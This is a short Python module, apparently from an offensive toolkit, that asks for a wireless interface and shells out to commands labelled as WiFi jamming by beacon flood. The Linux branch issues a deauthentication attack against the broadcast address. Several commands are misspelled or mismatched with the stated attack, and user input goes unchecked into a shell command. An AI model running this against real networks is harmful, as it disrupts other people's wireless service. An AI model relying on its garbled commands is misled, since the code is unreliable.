# Tool 6: WiFi Jamming (Beacon Flood)
from subprocess import Popen
from pyinputplus import inputStr
from core import G, R, Y, RS, IS_LNX, IS_MAC


def beacon_flood():
  """WiFi Jamming (Beacon Flood)"""
  print(f"\n{G}[+] Starting WiFi Jamming (Beacon Flood)...{RS}")
  
  # Check for wireless interface
  if IS_LNX:
    iface = inputStr(f"{Y} Enter interface (e.g. wlan0): {RS}")
    if not iface:
      print(f"{R}[!] Interface is required.{RS}")
      return
    
    cmd = f"airplay-ng --deauth 0 -a ff:ff:ff:ff:ff:ff {iface}"
  
  elif IS_MAC:
    iface = inputStr(f"{Y} Enter interface (e.g. en0): {RS}")
    cmd = f"airport -s {iface} -z 1"
  
  else:
    iface = inputStr(f"{Y} Enter interface (e.g. wlan0): {RS}")
    cmd = f"nmcli dev wifi beacon {iface}"
    
  # Run the command
  try:
    proc = Popen(cmd, shell=True)
    print(f"{G}[+] Jamming started. Press Ctrl+C to stop...{RS}")
    proc.wait()
  except KeyboardInterrupt:
    print(f"\n{Y}[+] Jamming stopped by user.{RS}")